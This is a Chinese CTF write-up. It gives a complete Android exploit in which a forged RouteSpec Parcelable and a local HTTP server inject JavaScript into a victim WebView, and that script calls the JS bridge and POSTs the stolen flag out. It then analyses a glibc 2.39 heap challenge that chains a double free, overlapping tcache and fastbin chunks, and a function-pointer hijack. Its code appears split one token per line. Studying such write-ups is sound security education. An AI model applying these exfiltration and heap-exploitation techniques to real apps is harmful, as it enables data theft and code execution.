 │ 2. 构造恶意 RouteSpec，startActivity 拉起 victim 的 RouterActivity
 ▼
victim RouterActivity
 │ 3. 解析 RouteSpec（攻击者全控）→ RoutePolicy.accept() 通过（字段全满足）
 ▼
victim WebVaultActivity
 │ 4. (bridgeMode & 2) != 0 → 注册 JS Bridge "Vault"
 │ 5. webView.loadUrl("http://127.0.0.1:8765/") → 加载攻击者页面
 ▼
攻击者的 JS（运行在 victim WebView 内，拥有 Vault 接口）
 │ 6. Vault.open(...) → 创建 trusted 会话（漏洞二），返回 handle + nonce
 │ 7. Vault.commit(handle, "seal=1&purpose=export&nonce=...") → 封印会话
 │ 8. Vault.export(handle) → 读出 flag（返回 flag 字符串）
 │ 9. XMLHttpRequest POST → http://127.0.0.1:8765/flag → 把 flag 回传给 exp
 ▼
exp HTTP server 收到 flag
 │ 10. Log.i("FLAG", flag) 输出到 logcat（checker 抓取判定）
```

0x04 关键技术点

1. 跨进程 Parcelable 的类名匹配 victim 通过 extras.getParcelable("route") 反序列化 RouteSpec。Parcel 的二进制里 内嵌了类的全限定名 ，反序列化时 victim 的 ClassLoader 要能找到这个类。

如果 exp 把 RouteSpec 类命名为 com.exp.pwn.RouteSpec ，victim 反序列化时会抛 ClassNotFoundException: com.exp.pwn.RouteSpec （因为 victim 进程里没有这个类）。

解法 ：在 exp 里创建一个 同名同包 的镜像类 com.sctf.victim.RouteSpec ，这样 Parcel 内嵌的类名就是 com.sctf.victim.RouteSpec ，victim 能用自己的 ClassLoader 解析。

2. Parcel 字段顺序必须匹配 victim 的 RouteSpec.createFromParcel() 根据 version 字段走不同分支：

```java
this
.
version 
=
 parcel
.
readInt
(
)
;

this
.
url 
=
 parcel
.
readString
(
)
;

if
 
(
(
this
.
version 
&
 
1
)
 
==
 
0
)
 
{
 
// 偶数：origin 在前，options 在后

 
this
.
origin 
=
 parcel
.
readString
(
)
;

 
this
.
options 
=
 parcel
.
readBundle
(
.
.
.
)
;

}
 
else
 
{
 
// 奇数：options 在前，origin 在后

 
this
.
options 
=
 parcel
.
readBundle
(
.
.
.
)
;

 
this
.
origin 
=
 parcel
.
readString
(
)
;

}
```

exp 的 writeToParcel() 必须用 相同的顺序 写入。选择 version = 3 （奇数），按 options → origin 顺序写：

```java
public
 
void
 
writeToParcel
(
Parcel
 dest
,
 
int
 flags
)
 
{

 dest
.
writeInt
(
version
)
;
 
// 3 (奇数)

 dest
.
writeString
(
url
)
;

 dest
.
writeBundle
(
options
)
;
 
// ← 奇数分支：options 先

 dest
.
writeString
(
origin
)
;
 
// origin 后

 dest
.
writeInt
(
bridgeMode
)
;

 dest
.
writeByteArray
(
proof
)
;

 dest
.
writeStringList
(
tags
)
;

 dest
.
writeLong
(
sessionId
)
;

}
```

3. commit() 的参数顺序

```java
public
 
String
 
commit
(
String
 handle
,
 
String
 claims
)
 
{
 
.
.
.
 
}
```

第一个参数是 handle （从 open() 返回值解析），第二个才是 claims 字符串。JS 调用时不能搞反：

```javascript
var
 openR 
=
 Vault
.
open
(
'origin=https%3A%2F%2Fvault.sctf.local'
)
;

var
 handle 
=
 openR
.
match
(
/
handle=([^&]+)
/
)
[
1
]
;

var
 nonce 
=
 openR
.
match
(
/
nonce=([^&]+)
/
)
[
1
]
;

Vault
.
commit
(
handle
,
 
'seal=1&purpose=export&nonce='
 
+
 nonce
)
;
 
// handle 在前！

var
 flag 
=
 Vault
.
export
(
handle
)
;
```

4. APK 格式兼容性 平台用 Android 9 的旧工具链解析 exp.apk。如果用新版 aapt2（SDK 35）打包，会写入 platformBuildVersionCode=35 和新式 resources.arsc， 旧版 aapt 解析失败 ，runner 显示 package: - ，直接拒绝安装 exp。

解法 ：用 platforms/android-28 的 android.jar 打包，确保 platformBuildVersionCode=28 ，并包含 resources.arsc ，格式与 victim.apk 对齐。同时 v1+v2+v3 三套签名全开。

5. 鲁棒性：startActivity 重试 平台上偶发出现 startActivity 静默失败（victim 没被拉起）。exp 后台开一个重试线程，检测到 WebView 没来连（HTTP server 没收到请求）就每隔几秒重新 fireIntent ，覆盖整个 TTL 窗口。

0x05 完整 EXP

exp 结构

```text
exp/
├── AndroidManifest.xml
├── build.sh # 一键构建脚本
└── src/
 ├── com/exp/pwn/
 │ └── MainActivity.java # 主逻辑：HTTP server + 触发 Intent + 回显
 └── com/sctf/victim/
 └── RouteSpec.java # 镜像类（同名同包，匹配 Parcel 类名）
```

AndroidManifest.xml

```markup
<?xml version="1.0" encoding="utf-8"?>

<
manifest
 
xmlns:
android
=
"
http://schemas.android.com/apk/res/android
"

 
package
=
"
com.exp.pwn
"

 
android:
versionCode
=
"
1
"

 
android:
versionName
=
"
1.0
"
>

 
<
uses-permission
 
android:
name
=
"
android.permission.INTERNET
"
 
/>

 
<
uses-sdk
 
android:
minSdkVersion
=
"
23
"
 
android:
targetSdkVersion
=
"
28
"
 
/>

 
<
application
 
android:
label
=
"
Exp
"
 
android:
usesCleartextTraffic
=
"
true
"
>

 
<
activity
 
android:
name
=
"
.MainActivity
"
 
android:
exported
=
"
true
"
>

 
<
intent-filter
>

 
<
action
 
android:
name
=
"
android.intent.action.MAIN
"
 
/>

 
<
category
 
android:
name
=
"
android.intent.category.LAUNCHER
"
 
/>

 
</
intent-filter
>

 
</
activity
>

 
</
application
>

</
manifest
>
```

RouteSpec.java（镜像类）

```java
package
 
com
.
sctf
.
victim
;

import
 
android
.
os
.
Parcel
;

import
 
android
.
os
.
Parcelable
;

import
 
java
.
util
.
ArrayList
;

/** 镜像 victim 的 RouteSpec，使 Parcel 内嵌类名能被 victim 的 ClassLoader 解析。 */

public
 
class
 
RouteSpec
 
implements
 
Parcelable
 
{

 
public
 
int
 version
;

 
public
 
String
 url
;

 
public
 
String
 origin
;

 
public
 
android
.
os
.
Bundle
 options
;

 
public
 
int
 bridgeMode
;

 
public
 
byte
[
]
 proof
;

 
public
 
ArrayList
<
String
>
 tags
;

 
public
 
long
 sessionId
;

 
public
 
RouteSpec
(
)
 
{
}

 
@Override

 
public
 
void
 
writeToParcel
(
Parcel
 dest
,
 
int
 flags
)
 
{

 
// version=3 奇数分支：options 在 origin 之前

 dest
.
writeInt
(
version
)
;

 dest
.
writeString
(
url
)
;

 dest
.
writeBundle
(
options
)
;

 dest
.
writeString
(
origin
)
;

 dest
.
writeInt
(
bridgeMode
)
;

 dest
.
writeByteArray
(
proof
)
;

 dest
.
writeStringList
(
tags
)
;

 dest
.
writeLong
(
sessionId
)
;

 
}

 
@Override
 
public
 
int
 
describeContents
(
)
 
{
 
return
 
0
;
 
}

 
public
 
static
 
final
 
Creator
<
RouteSpec
>
 
CREATOR
 
=
 
new
 
Creator
<
RouteSpec
>
(
)
 
{

 
public
 
RouteSpec
 
createFromParcel
(
Parcel
 in
)
 
{
 
return
 
new
 
RouteSpec
(
)
;
 
}

 
public
 
RouteSpec
[
]
 
newArray
(
int
 size
)
 
{
 
return
 
new
 
RouteSpec
[
size
]
;
 
}

 
}
;

}
```

MainActivity.java（核心）

```java
package
 
com
.
exp
.
pwn
;

import
 
android
.
app
.
Activity
;

import
 
android
.
content
.
ComponentName
;

import
 
android
.
content
.
Context
;

import
 
android
.
content
.
Intent
;

import
 
android
.
net
.
Uri
;

import
 
android
.
os
.
Bundle
;

import
 
android
.
util
.
Log
;

import
 
java
.
io
.
*
;

import
 
java
.
net
.
*
;

import
 
com
.
sctf
.
victim
.
RouteSpec
;

public
 
class
 
MainActivity
 
extends
 
Activity
 
{

 
static
 
final
 
String
 
VICTIM_PKG
 
=
 
"com.sctf.victim"
;

 
static
 
final
 
String
 
TAG
 
=
 
"PWN"
;

 
static
 
final
 
int
 
PORT
 
=
 
8765
;

 
static
 
final
 
String
 
MY_URL
 
=
 
"http://127.0.0.1:"
 
+
 
PORT
 
+
 
"/index.html"
;

 
static
 
volatile
 
String
 sCaptured 
=
 
null
;

 
static
 
volatile
 
boolean
 sWebViewHit 
=
 
false
;

 
@Override

 
protected
 
void
 
onCreate
(
Bundle
 savedInstanceState
)
 
{

 
super
.
onCreate
(
savedInstanceState
)
;

 
startServer
(
)
;

 
fireIntent
(
)
;

 
// 重试：如果 WebView 没来连，定期重新触发

 
new
 
Thread
(
(
)
 
->
 
{

 
for
 
(
int
 i 
=
 
0
;
 i 
<
 
40
 
&&
 sCaptured 
==
 
null
 
&&
 
!
sWebViewHit
;
 i
++
)
 
{

 
try
 
{
 
Thread
.
sleep
(
3000
)
;
 
}
 
catch
 
(
InterruptedException
 ignored
)
 
{
}

 
if
 
(
!
sWebViewHit
)
 
fireIntent
(
)
;

 
}

 
}
)
.
start
(
)
;

 
}

 
private
 
void
 
fireIntent
(
)
 
{

 
Intent
 intent 
=
 
new
 
Intent
(
"com.sctf.victim.OPEN"
)
;

 intent
.
setPackage
(
VICTIM_PKG
)
;

 intent
.
addCategory
(
Intent
.
CATEGORY_DEFAULT
)
;

 intent
.
setComponent
(
new
 
ComponentName
(
VICTIM_PKG
,
 
VICTIM_PKG
 
+
 
".RouterActivity"
)
)
;

 
RouteSpec
 r 
=
 
new
 
RouteSpec
(
)
;

 r
.
version 
=
 
3
;

 r
.
url 
=
 
MY_URL
;

 r
.
origin 
=
 
"https://vault.sctf.local"
;

 
Bundle
 opts 
=
 
new
 
Bundle
(
)
;

 opts
.
putBoolean
(
"signed"
,
 
true
)
;

 r
.
options 
=
 opts
;

 r
.
bridgeMode 
=
 
2
;

 r
.
proof 
=
 
new
 
byte
[
]
{
1
,
 
2
,
 
3
,
 
4
}
;

 r
.
tags 
=
 
new
 
ArrayList
<
>
(
)
;

 r
.
sessionId 
=
 
0
x1122334455667788L
;

 intent
.
putExtra
(
"route"
,
 r
)
;
 
// putExtras 也可

 intent
.
addFlags
(
Intent
.
FLAG_ACTIVITY_NEW_TASK
)
;

 
try
 
{

 
startActivity
(
intent
)
;

 
}
 
catch
 
(
Exception
 e
)
 
{

 
Log
.
e
(
TAG
,
 
"fireIntent failed: "
 
+
 e
)
;

 
}

 
}

 
// ---------- HTTP server 托管 JS payload + 接收回传的 flag ----------

 
private
 
void
 
startServer
(
)
 
{

 
new
 
Thread
(
(
)
 
->
 
{

 
try
 
(
ServerSocket
 ss 
=
 
new
 
ServerSocket
(
PORT
)
)
 
{

 
while
 
(
true
)
 
{

 
try
 
(
Socket
 s 
=
 ss
.
accept
(
)
)
 
{
 
handle
(
s
)
;
 
}

 
catch
 
(
IOException
 ignore
)
 
{
}

 
}

 
}
 
catch
 
(
Exception
 e
)
 
{
 
Log
.
e
(
TAG
,
 
"srv "
 
+
 e
)
;
 
}

 
}
)
.
start
(
)
;

 
}

 
private
 
void
 
handle
(
Socket
 s
)
 
{

 
try
 
{

 
BufferedReader
 br 
=
 
new
 
BufferedReader
(
new
 
InputStreamReader
(
s
.
getInputStream
(
)
)
)
;

 
String
 reqLine 
=
 br
.
readLine
(
)
;

 
String
 path 
=
 reqLine
.
split
(
" "
)
[
1
]
;

 
int
 clen 
=
 
0
;

 
String
 line
;

 
while
 
(
(
line 
=
 br
.
readLine
(
)
)
 
!=
 
null
 
&&
 line
.
length
(
)
 
>
 
0
)
 
{

 
if
 
(
line
.
toLowerCase
(
)
.
startsWith
(
"content-length:"
)
)

 clen 
=
 
Integer
.
parseInt
(
line
.
substring
(
15
)
.
trim
(
)
)
;

 
}

 
char
[
]
 body 
=
 
new
 
char
[
Math
.
max
(
0
,
 clen
)
]
;

 
if
 
(
clen 
>
 
0
)
 br
.
read
(
body
)
;

 
String
 bodyStr 
=
 
new
 
String
(
body
)
;

 sWebViewHit 
=
 
true
;

 
if
 
(
path
.
startsWith
(
"/flag"
)
)
 
{

 
String
 flag 
=
 
Uri
.
decode
(
bodyStr
)
;

 
Log
.
i
(
"FLAG"
,
 flag
)
;
 
// ★ checker 抓取

 
Log
.
i
(
TAG
,
 
"FLAG="
 
+
 flag
)
;

 
writeFiles
(
flag
)
;

 
respond
(
s
,
 
"text/plain"
,
 
"ok"
)
;

 
return
;

 
}

 
// 默认：返回 JS payload

 
String
 js 
=

 
"function go(){try{"

 
+
 
" var r=Vault.open('origin=https%3A%2F%2Fvault.sctf.local');"

 
+
 
" var h=r.match(/handle=([^&]+)/)[1];"

 
+
 
" var n=r.match(/nonce=([^&]+)/)[1];"

 
+
 
" Vault.commit(h,'seal=1&purpose=export&nonce='+n);"

 
+
 
" var t=Vault.export(h);"
 
// ★ flag

 
+
 
" var x=new XMLHttpRequest();x.open('POST','/flag',false);"

 
+
 
" x.send(encodeURIComponent(t));"
 
// 回传

 
+
 
"}catch(e){}}"

 
+
 
"setTimeout(go,300);"
;

 
String
 html 
=
 
"<script>"
 
+
 js 
+
 
"</script>"
;

 
respond
(
s
,
 
"text/html; charset=utf-8"
,
 html
)
;

 
}
 
catch
 
(
Exception
 e
)
 
{
 
Log
.
e
(
TAG
,
 
"handle "
 
+
 e
)
;
 
}

 
}

 
private
 
void
 
respond
(
Socket
 s
,
 
String
 ct
,
 
String
 body
)
 
throws
 
IOException
 
{

 
byte
[
]
 b 
=
 body
.
getBytes
(
"UTF-8"
)
;

 
String
 head 
=
 
"HTTP/1.1 200 OK\\r\\nContent-Type: "
 
+
 ct 
+
 
"\\r\\n"

 
+
 
"Content-Length: "
 
+
 b
.
length 
+
 
"\\r\\nConnection: close\\r\\n\\r\\n"
;

 s
.
getOutputStream
(
)
.
write
(
head
.
getBytes
(
"UTF-8"
)
)
;

 s
.
getOutputStream
(
)
.
write
(
b
)
;

 
}

 
private
 
void
 
writeFiles
(
String
 flag
)
 
{

 
try
 
{
 
openFileOutput
(
"flag.txt"
,
 
MODE_PRIVATE
)
.
write
(
flag
.
getBytes
(
)
)
;
 
}
 
catch
 
(
Exception
 e
)
 
{
}

 
}

}
```

build.sh（构建脚本）

```bash
#!/usr/bin/env bash

set
 
-euo
 pipefail

BT
=
"/home/n1ght/Android/Sdk/build-tools/35.0.0"

ANDROID_JAR
=
"/home/n1ght/Android/Sdk/platforms/android-28/android.jar"
 
# ★ 必须用 API28

# 1. javac → .class

# 2. d8 --min-api 23 → classes.dex

# 3. aapt2 link -I $ANDROID_JAR ... → 含 resources.arsc 的 base.apk

# 4. zip 加入 classes.dex

# 5. zipalign 4

# 6. apksigner sign --v1 --v2 --v3 全开
```

0x06 本地验证 在 Android 9（API 28）x86_64 模拟器上：

```text
I PWN : http up on 8765
I PWN : fireIntent startActivity OK
D SctfVaultBridge: open handle=h-... trusted=true ← origin 伪造成功
D SctfVaultBridge: commit handle=h-... sealed=true ← 会话封印成功
I SctfVaultBridge: exported proof via bridge ← export() 抵达终点
I PWN : REQ POST /flag clen=25
I FLAG : ERR_FileNotFoundException ← 本地无 flag 文件，链路已通
```

植入 flag 文件后， export() 返回真实 flag， FLAG tag 输出到 logcat，checker 匹配成功。

0x07 总结

| 环节 |

| 漏洞 / 技巧 |

| 路由校验绕过 |

| RouteSpec 字段全由攻击者控制，无密码学校验 |

| 信任伪造 |

| trusted 基于 RouteSpec.origin （可控），而非 WebView 实际 URL |

| 会话封印 |

| commit(handle, claims) 用 open() 返回的 nonce 构造正确 claims |

| flag 泄露 |

| export() 四道门全过，返回 TokenVault 读出的 flag |

| 跨进程 Parcel |

| 镜像类同名同包 com.sctf.victim.RouteSpec ，字段顺序匹配 version 分支 |

| 回传 |

| WebView JS → XMLHttpRequest POST → exp HTTP server → logcat |

| 平台兼容 |

| android-28 jar 打包 + v1/v2/v3 签名 + startActivity 重试 |

核心思想 ：这是一个典型的”信任锚点错位”漏洞——系统把信任建立在攻击者可控的元数据（RouteSpec.origin）上，而不是实际的运行时事实（WebView 的真实来源）。配合完全无校验的路由策略，整条链从 Intent 注入一路打到 flag 泄露。

### UBW

题目分析

保护检查

checksec保护全开

```bash
➜ UBW checksec ./UBW
 Arch: amd64-64-little
 RELRO: Full RELRO
 Stack: Canary found
 NX: NX enabled
 PIE: PIE enabled
 RUNPATH: 
'./'
```

Seccomp BPF (9 条指令)

```text
[0] LD arch [1] JEQ 0xc000003e (x86_64) else KILL
[2] LD syscall [3-4] JEQ execve/execveat → ERRNO(1) else ALLOW
[5] RET ALLOW
```

只禁 execve/execveat, open/read/write 可用。

子进程

题目主体是父子两个进程，子进程是个功能菜单，可以进行堆块的分配、释放、查看以及重分配+复制。

其中temper的重分配+复制操作存在漏洞，realloc操作会将dst原堆块进行释放，后面又会对src堆块进行释放，这里没有校验dst和src索引是否相同，如果dst和src相同的话，就会导致double free漏洞的产生。

这里的heap_list大小是0x20，同时heap_list[26]位置会被赋上一个指向bss段的指针，进行指针解引用能得到sub_3CC740的函数指针，故可以通过reveal查看堆块26得到elf基地址。

trace分配的时候会输出分配的堆块指针，可以泄露堆地址。

同时trace分配堆块操作结尾存在一个函数指针的调用，但是调用前会检查，这里的 (psub_3CC740 - sub_3CC730) >> n4)| ((psub_3CC740 - sub_3CC730) << 60)) > 1 ，本质等于比较 psub_3CC740-sub_3CC730 == 0 or 0x10 ，即这个函数指针要不就指向sub_3CC730要不就是指向sub_3CC740，sub_3CC740是默认的情况，重点在于sub_3CC730。

sub_3CC730则是传递调用到sub_3CC840函数。

该函数会根据先前传入的&psub_3CC740指针进行校验操作，即我们的&psub_3CC740地址数据结构如下：

```text
0x0: sub_3CC730
0x8: pointer
pointer+0: sub_3CC760
pointer+8: sub_3CC780
```

这里会调用sub_3CC7C0函数，会触发一次断点，被父进程捕捉。

之后它还会调用*(pointer+8)的函数sub_3CC780，并传入参数pointer。

sub_3CC780函数会将pointer传给r10，然后调用sub_3CC760。

sub_3CC760函数会根据[r10+0x18]进行call调用，[[r10+0x10]]进行jmp调用。

这里如果结合后文的话能够推断出它理论上必须是一个递归操作，即 jmp [r10] 必须重新指向sub_3CC760。

这里的r10结构体则是：

```text
0x0: next_handler ; 理应固定为sub_3CC760
0x8: null
0x10: next
0x18: callback
```

由此会一直遍历整个链条，通过next_handler来调用每个节点的callback函数。

父进程

当子进程触发前文提到的断点操作时，开始进行调试ptrace。

ptrace的目的是进行子进程的沙盒限制，这里的核心检查有：

代码段检查

rip只能落到elf的text段。

call/jmp间接跳转检查

这里先会进行n2的赋值，若是进行的间接call调用则必须保证是从loc_3CC76D发起的，此时n2则会赋值给2，间接jmp的话则是赋值为4。

之后检查call/jmp的地址是否是函数开头（检查endbr64）。

然后会检查call的地址是否位于沙盒表，命中则正常调用，反之异常退出。

命中时会让v41自增1，这代表call的轮次，同时这里还会进行一个hash运算，后续syscall检查的时候会涉及。

每一轮都会根据call对应的沙盒函数hash进行一次hash运算，hash运算公式是：

```text
new_hash = rol(old_hash ^ table_hash, 17) * 0x9e3779b185ebca87 + 0x94d049bb133111eb;
```

只有间接跳转call会触发轮次递增和hash运算。

同时call r11的返回地址必须是loc_3CC770，即必须回到sub_3CC760的原本执行流程。

syscall检查

这里的stream代表syscall的轮次数，v41代表call r11的轮次数，v44代表当前的hash值，这里目的是固定syscall位于第几轮，并要求前面轮次计算到的hash符合d当前syscall对应的hash值。

这意味着我们第0x23、0x2D、0x3A轮必须调用syscall，并且前面轮次计算得到的hash要匹配该轮syscall的hash。

漏洞利用

double free到bss段劫持

题目是2.39的glibc，这意味着是直接double free tcachebin是不允许的，同时又因为是同一时间double free，不能在中间穿插其他free操作，故直接进行tcachebin+fastbin的double free利用也是不可行的，就只剩tcachebin和unsortedbin的double free利用了。

这里需要利用unsortedbin的合并机制，保证在第一次free时进入到unsortedbin，第二次free则会进入tcachebin。

步骤如下：

申请8个0x120大小的堆块（标号0-7），释放1-7号的7个堆块，将其全部置入tcachebin，使得0x120的tcachebin槽位满上，再释放0号堆块使其进入unsortedbin。

申请8个0x100大小的堆块（标号0-7），其中0号是从刚刚释放的0x120大小unsortedbin切割而来的，会与剩余0x20大小的unsortedbin相邻，释放1-7号的7个堆块，将其全部置入tcachebin，使得0x100的tcachebin槽位满上。

申请1个0x120大小的堆块（标号8）。此时0x120的tcachebin槽位空1。

利用temper触发0号堆块的double free，第一次realloc触发的free将0号堆块释放，因为0x100的tcachebin槽位已满，此时0号堆块会与剩余0x20大小的相邻unsortedbin合并得到0x120的unsortedbin。第二次free会再次释放0号堆块，这个时候size是0x120，又因为0x120的tcachebin有一个空槽，使得0号堆块被二次链入到tcachebin中，实现tcachebin和unsortedbin双持有。

因为我们的termper操作会在第二次free前将数据进行合并到realloc创建的新堆块并进行输出，而第一次free是将堆块释放进unsortedbin的，这就使得此次数据合并会将unsortedbin的fd合并进来并输出，由此泄露libc。

然后我们重新申请0x120大小的堆块（标号0），并同时恢复fd和bk，让0号堆块变回unsortedbin的合法堆块，再次申请0x80大小的堆块（标号1），从而切割我们的0x120大小的堆块。此时我们就同时持有两个相同的堆块指针了，并且因为切割使得堆块size变成了0x80，符合fastbin入链要求。

接下来就是进行 tcachebin和fastbin双持有的实现，步骤如下：

申请7个0x80大小堆块（标号2-8），并全部释放，此时0x80的tcachebin是满的。

释放0号堆块，进入到fastbin，fastbin的bk为空。

申请1个0x80大小堆块（标号9），优先从tcachebin分配，此时空出一个槽位。

释放1号堆块（和0号重叠），因为fastbin的bk为空所以可以绕过key的检查。

此时如果重新申请1号堆块，即可进行fastbin的劫持。

由于2.39版本的glibc对fastbin的fd也使用的key加密，并进行了解密后fd指针的0x10字节对齐检查，所以我们不能随意的劫持fastbin的fd为任意地址，这里我们选择进行扩展溢出的利用。步骤如下：

申请三个相邻的0x300大小堆块（标号2-4），按照4、3、2的顺序分别释放他们。

重新申请得到2号堆块，并在堆块末尾布置一个fastbin的fake chunk (size: 0x80, fd: key ^ 0)。延续上文，从0x80的tcachebin中重新申请1号堆块进行0x80的fastbin劫持，fd指向这个fakechunk。

继续申请6个0x80大小的堆块清空tcachebin，此时tcachebin清空。再次申请得到1个0x80大小堆块就会触发fastbin put in tcachebin的操作，此时这个fake chunk将被put进tcachebin。

再去申请0x80大小堆块即可劫持fake chunk并越界修改3号0x300大小堆块的fd，实现tcachebin attack。

最后利用tcachebin attack劫持tcachebin table即可实现任意地址分配，但想任意地址劫持还需要过check_chunk这一关。

temper的realloc和trace的malloc都会在申请过后调用check_chunk函数进行检查，它有两部分检查。

第一部分是进行程序段的检查，分配的地址如果是ELF段的可写地址则将a1[8]即*(_BYTE *)(v2 - 16)置1，此时就不需要进行第二部分检查了。

第二部分则是检查分配的地址是否为heap段或者匿名段，是则放行，反之则检查失败。

由此我们可以利用tcachebin劫持elf的bss、data段以及heap和匿名段。在trace函数分析的时候我们知道bss段是有个函数指针psub_3CC740的，预期解大概率就是劫持这个函数指针从而进行后续利用了。不过赛后我才发现非预期可以利用largebin attack打house of apple2，这个可以绕过check_chunk的检查。

函数指针劫持到沙盒call rop

前文中我们可以了解到，可以通过函数指针劫持控制执行流走向sub_3CC760函数，并能控制这里r10指向的内存，从而实现有限制的call和jmp。

```text
0x0: next_handler ; 理应固定为sub_3CC760
0x8: null
0x10: next
0x18: callback
```

如果没有沙盒限制，这里完全可以通过如下两个gadget实现rop。前面通过tcache table劫持0x20的tcache为任意地址，此时rdi为0，malloc申请得到这个任意地址，然后 xchg rsp, rax; ret 实现rop的跳转。

```text
xchg_rsp_rax = ebase + 0x00000000003679a1
malloc = ebase + 0x3CE570
```

但是这里严格限制了沙盒的rip，只能是elf text段不能是libc，call r11和jmp [r10]都必须指向函数开头，特别是call r11必须得是沙盒函数开头，且ret必须回到loc_3CC770。

实际上根据函数结构和我们先前的结构体还原以及沙盒限制，能够推测出这里是一个遍历节点并调用callback的操作。

只要我们设置next_handler始终为sub_3CC760函数，他就可以遍历我们的整个链条，并进行无限次数的沙盒内函数call。

同时这里的call又严格的syscall轮次限制，还有hash限制，故我们需要通过语义限定和爆破的手法来拿到最终的call链条。

沙盒函数有12000个，纯爆破的次数是12000^0x23+12000^(0x2d-0x23)+12000^(0x3a-0x2d)，这肯定是不可能的。

沙盒函数的格式基本上都是清一色的混淆格式，所以我们需要进行语义上的分析和推导。

首先是进行初步筛选，这里可以知道我们的r10必须保证不被这个函数call改变，因为一旦改变就会影响我们的遍历，所以这里我们可以直接通过unicorn模拟运行所有沙盒函数，筛选出r10没被改变的沙盒函数。（unicorn模拟执行脚本：emulate_table_funcs.py）

```bash
➜ UBW python3 emulate_table_funcs.py 
--limit
 
12000
 --only-reg r10 
|
 
grep
 
'0x558295'

idx
=
0xcf 
start
=
0xc9670 
end
=
0xc9729 
hash
=
0xf76f2edaf3c1f2fb 
status
=
OK 
r10
=
0x558295f02250

idx
=
0xe2 
start
=
0xca9e0 
end
=
0xcaa9a 
hash
=
0xe2da63eab91a64db 
status
=
OK 
r10
=
0x558295f02250

idx
=
0x140 
start
=
0xd0b30 
end
=
0xd0bed 
hash
=
0x34cde3d1461612b3 
status
=
OK 
r10
=
0x558295f02250

idx
=
0x20a 
start
=
0xdddf0 
end
=
0xddeaa 
hash
=
0xec6db4db632d126b 
status
=
OK 
r10
=
0x558295f02250

idx
=
0x223 
start
=
0xdf8b0 
end
=
0xdf969 
hash
=
0x8e6adf0fb2eb81e3 
status
=
OK 
r10
=
0x558295f02250

..
.
```

进入call r11时初始寄存器值为，但是在对比运算的时候最后考虑将是0的值进行修改，防止 xor rdx, rdx 这种操作函数被忽略：

```python
INITIAL_REGS 
=
 
{

 
"rax"
:
 
0x1B
,

 
"rbx"
:
 
0x558295F02240
,

 
"rcx"
:
 
0x7F9B4BDCB5A4
,

 
"rdx"
:
 
0x0
,

 
"rsi"
:
 
0x7F9B4BEB3643
,

 
"rdi"
:
 
0x0
,

 
"rbp"
:
 
0x7FFD0C2B5660
,

 
"rsp"
:
 
0x7FFD0C2B5608
,

 
"r8"
:
 
0x1A
,

 
"r9"
:
 
0x0
,

 
"r10"
:
 
0x558295F02250
,

 
"r11"
:
 
0x558295BA7370
,

 
"r12"
:
 
0x7F9B4BEB36B0
,

 
"r13"
:
 
0x558295F02240
,

 
"r14"
:
 
0x558295F02240
,

 
"r15"
:
 
0x7F9B4BCABA80
,

 
"rip"
:
 
0x558295EB776D
,

 
"eflags"
:
 
0x202
,

}
```

第二步，因为只有三次syscall，而题目又有execve/execveat的禁用，那就大概率对应的orw三个调用了，而实际上我们也能知道部分相关的寄存器值。例如open操作，rax必须是2，rdi是可控地址（大概率从r10之类的指向可控内存地址的寄存器获取的），rsi是0。

由此我们需要关注的就是针对每个寄存器找到会对其值有影响的相关函数。

```bash
➜ UBW python3 emulate_table_funcs.py --only-reg rax 
--start
 0xc9670,0xca9e0,0xd0b30,0xdddf0,0xdf8b0,0xfd1a0,0x11fa00,0x121b20,0x144260,0x151440,0x155ba0,0x160750,0x16e190,0x189530,0x199d30,0x19c930,0x1a2240,0x1ad030,0x1bc930,0x1c3470,0x1ca2e0,0x1d0e80,0x1d1470,0x1d1a70,0x1d6650,0x2211e0,0x241ee0,0x249720,0x24e730,0x258900,0x261d30,0x265aa0,0x267140,0x283070,0x288010,0x28f220,0x2bf040,0x2c9d30,0x2ce030,0x2ea2b0,0x2eb160,0x2fe330,0x307aa0,0x309cc0,0x31a020,0x32fb70,0x33dfe0,0x359b90,0x35cac0,0x361460,0x361be0,0x391f80,0x39c3d0,0x3a0300,0x3a6fa0,0x3b0c70,0x3ca1b0 
|
 
grep
 
-v
 
"rax=0x1b"

# base=0x558295aeb000 entries=57

idx
=
0xd40 
start
=
0x199d30 
end
=
0x199dfb 
hash
=
0x3e257d99af18f79f 
status
=
OK 
rax
=
0xb9

idx
=
0x1091 
start
=
0x1d1470 
end
=
0x1d152a 
hash
=
0xcd0053d8afc5c199 
status
=
OK 
rax
=
0x3c

idx
=
0x196b 
start
=
0x265aa0 
end
=
0x265b5c 
hash
=
0x34cde3d1461612b3 
status
=
OK 
rax
=
0x95f02240

idx
=
0x1beb 
start
=
0x28f220 
end
=
0x28f2de 
hash
=
0xf597c2ccfdeb7cb5 
status
=
OK 
rax
=
0xd8

idx
=
0x2150 
start
=
0x2ea2b0 
end
=
0x2ea371 
hash
=
0x183337b4c28b3731 
status
=
OK 
rax
=
0xc

idx
```
